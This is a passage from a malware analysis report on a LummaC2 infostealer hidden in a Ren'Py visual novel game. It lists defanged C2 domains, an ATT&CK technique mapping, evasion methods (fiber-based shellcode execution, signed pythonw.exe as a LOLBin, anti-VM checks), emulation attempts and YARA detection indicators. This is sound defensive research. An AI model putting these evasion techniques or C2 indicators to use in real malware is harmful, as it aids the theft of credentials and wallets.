| `navstarx[.]shop` | .shop |
| `bugildbett[.]top` | .top |
| `latchclan[.]shop` | .shop |
| `spacedbv[.]world` | .world |
| `starcloc[.]bet` | .bet |
| `rambutanvcx[.]run` | .run |
| `galxnetb[.]today` | .today |
| `pomelohgj[.]top` | .top |
| `scenarisacri[.]top` | .top |
| `jawdedmirror[.]run` | .run |
| `changeaie[.]top` | .top |
| `lonfgshadow[.]live` | .live |
| `liftally[.]top` | .top |
| `nighetwhisper[.]top` | .top |
| `salaccgfa[.]top` | .top |
| `zestmodp[.]top` | .top |
| `owlflright[.]digital` | .digital |
| `clarmodq[.]top` | .top |
| `piratetwrath[.]run` | .run |
| `hemispherexz[.]top` | .top |
| `quilltayle[.]live` | .live |
| `equatorf[.]run` | .run |
| `latitudert[.]live` | .live |
| `longitudde[.]digital` | .digital |
| `climatologfy[.]top` | .top |
| `starofliught[.]top` | .top |
| `explorebieology[.]run` | .run |

*Source: CISA/FBI Joint Advisory AA25-141B (May 21, 2025). STIX data: [AA25-141B STIX JSON](https://www.cisa.gov/sites/default/files/2025-05/AA25-141B-Threat-Actors-Deploy-LummaC2-Malware-to-Exfiltrate-Sensitive-Data-from-Organizations.stix_.json)*

</details>

---

## MITRE ATT&CK Mapping

| ID | Technique | Evidence |
|---|---|---|
| **T1204.002** | User Execution: Malicious File | Disguised as visual novel game |
| **T1036.005** | Masquerading: Match Legitimate Name | `pythonw.exe` → `crepectl.exe` |
| **T1027.002** | Software Packing | Triple encoding + XOR shellcode |
| **T1027.009** | Embedded Payloads | `resources.pak` inside game data |
| **T1140** | Deobfuscate/Decode Files | XOR + reverse-base64-zlib chain |
| **T1497.001** | System Checks (VM/Sandbox) | `planner/` module (30+ checks) |
| **T1059.006** | Python | Python 3.9 (dropper) + 3.14 (loader) |
| **T1106** | Native API | `VirtualAlloc`, `memcpy`, `CreateFiber` |
| **T1055.004** | Asynchronous Procedure Call (Fiber) | `CreateFiber` + `SwitchToFiber` |
| **T1218** | System Binary Proxy Execution | Signed pythonw.exe as LOLBin |
| **T1564.003** | Hidden Window | `SW_HIDE` + `DETACHED_PROCESS` |
| **T1622** | Debugger Evasion | NOP sled, `sleep()`, `cpu_count` check |
| **T1105** | Ingress Tool Transfer | ZIP extracted to `%TEMP%` |
| **T1547** | Boot/Logon Autostart (potential) | `log.exe` secondary payload |
| **T1071.001** | Application Layer Protocol: HTTP | LummaC2 POST-based C2 communication |
| **T1082** | System Information Discovery | Username/hostname hashing (anti-researcher) |
| **T1119** | Automated Collection | Browser credentials, cookies, crypto wallets |
| **T1217** | Browser Information Discovery | Chromium/Mozilla profile enumeration |

---

## Considerations and Conclusions

### Attack Sophistication Assessment

This is quite an **advanced** piece of malware, and advanced in multiple ways:

1. **Social Engineering**: Using a full Ren'Py game as a delivery method, and then delivering it from a trusted emulation website, would be appealing enough to some sleepy person not to think twice about it.

2. **Defense Evasion**: By not writing any executable to disk (fileless, using only memory shellcode), using Microsoft-signed binaries to execute, and utilizing fiber-based execution rather than threads (to evade EDR heuristics based on monitoring threads), this malware avoids many detection methods.

3. **Operational Security**: Through various encryptions and encodings, along with randomized variable names and even some corrupted marshaled bytecode, this malware makes itself difficult to analyze.

4. **Modularity**: The use of a `.key` file to specify configuration details makes me think this malware is more of a **builder/framework** that the attacker can swap out payloads, keys and even executables for without needing to change the dropper itself.

### Confirmed Malware Family

Public threat intelligence correlation confirmed this sample:

- **SHA256 `7123e1514b939b165985560057fe3c761440a9fff9783a3b84e861fd2888d4ab`** is indexed in ANY.RUN, FileScan.io, and VirusTotal with detections from multiple AV engines.
- **Campaign: "RenEngine"** - A 2025-2026 campaign documented by Kaspersky (`Trojan.Python.Agent.nb`), Offseq, and Cyderes that exploits the Ren'Py visual novel engine to distribute infostealers.
- **Loader: HijackLoader** - A modular loader that uses DLL side-loading and module stomping for payload delivery.
- **Payload: Lumma Stealer (LummaC2)** - A Malware-as-a-Service (MaaS) information stealer targeting browser credentials, cookies, cryptocurrency wallets, 2FA tokens, and session data. First appeared on Russian-language forums in 2022.
- **CISA/FBI Advisory: AA25-141B** (May 21, 2025) - "Threat Actors Deploy LummaC2 Malware to Exfiltrate Sensitive Data from Organizations." Provides STIX-formatted IOC lists with 115 known C2 domains.
- **Known C2 domain (campaign-specific):** `explorebieology[.]run`.
- **Geographic targeting:** Russia, Brazil, Turkey, Spain, Germany.
- **C2 infrastructure:** Lumma rotates C2 domains frequently, using TLDs `.shop`, `.top`, `.run`, `.digital`, `.live`, `.pw`, `.site`, `.world`, `.fun`, `.today`, `.icu`, `.bet` behind Cloudflare CDN. Some C2 addresses are resolved dynamically from Steam community profiles or Telegram channels as fallback.
- **LummaC2 behavior (per CISA):** Decrypts callback C2 domains at runtime, sends POST requests to find active C2, receives JSON-formatted commands for data theft. Includes a self-destruct failsafe that checks username/hostname hash against hardcoded values (`0x56CF7626` / `0xB09406C7`) - likely the malware author's own machine.

### Shellcode Emulation Attempts

Multiple emulation attempts were performed to decrypt the self-modifying shellcode:

1. **Unicorn Engine v2 (basic):** 99M instructions executed, 0 bytes modified in-place. The decoder writes to a dynamically calculated address, not in-place.
2. **Unicorn Engine v2 (tracked writes):** 199M instructions with memory write hooks. Only 1 byte written to the code region. The decoder target address (EDX=`0x00bfff9c`) was outside mapped memory.
3. **Unicorn Engine v2 (full memory + PEB/TEB):** 297M instructions with expanded memory mapping (4MB), auto-mapping of unmapped pages, and simulated TEB/PEB structures. The decoded content was written to dynamically allocated region but the decoder required additional API stubs (`VirtualAlloc` simulation) that pure Unicorn cannot provide.
4. **Speakeasy (Mandiant):** Installation succeeded but the bundled `unicorn==1.0.2` is incompatible with Python 3.12+ (`distutils`/`pkg_resources` removed). Would require Python 3.9-3.11 or a native Speakeasy build.

**Conclusion:** The shellcode employs anti-emulation techniques (dynamic address calculation, potential API-dependent decoding) that require full Windows API emulation (Speakeasy with compatible Python, or `scdbg` on Windows) rather than bare CPU emulation.

### Completeness of Analysis

We were able to **fully deobfuscate** the entire attack chain from the initial lure to the shellcode loader - 6 of the 7 stages were fully decoded. The last stage (the actual shellcode) could not be decrypted (it's XOR self-decrypting), but we were able to characterize it (disassemble the decoder stub, etc.) and know that it's a certain size and meant for a certain architecture.

In the absence of the decoded stage 7 shellcode, we can still fill in the blanks with **threat intelligence** - we know this family (LummaC2), this active campaign (RenEngine) and even, thanks to the CISA/FBI advisory, that there are 115 known C2 domains.

---

## Future Work

1. The easiest way to decrypt the 194KB of shellcode is to use `speakeasy` in Python 3.9-3.11, or `scdbg` on Windows VM, to emulate the decryption. Among other things, this would give you:
   - The exact domains/IPs this sample connects to (C2)
   - Details of how the implant operates (e.g. sleep/jitter, user-agent, etc) and protocol to use to connect to C2
   - A Cobalt Strike watermark or a Lumma build ID

2. To actually see what the sample does (as opposed to what it says it'll do), you can run it in any number of sandbox environments, e.g. ANY.RUN or Cape Sandbox. Among other things, you can then capture the actual C2 traffic (e.g. the POST requests, JSON commands, etc), see what it's looking to steal, and how it's trying to remain persistent.

3. Decompile `steamapi.pyc` (using Python 3.9 and `decompyle3`) and see if there's anything else it does to steal data.

4. You can also write YARA rules to detect this malware using, for example:
   - The XOR key `TqDLmrBbmyw` stored in a `.key` file
   - The presence of a function named `qcbgcbyi` in ASAR files
   - The use of a Fiber-based approach to loading shellcode
   - The byte signature of the NOP sled + XOR decoder stub
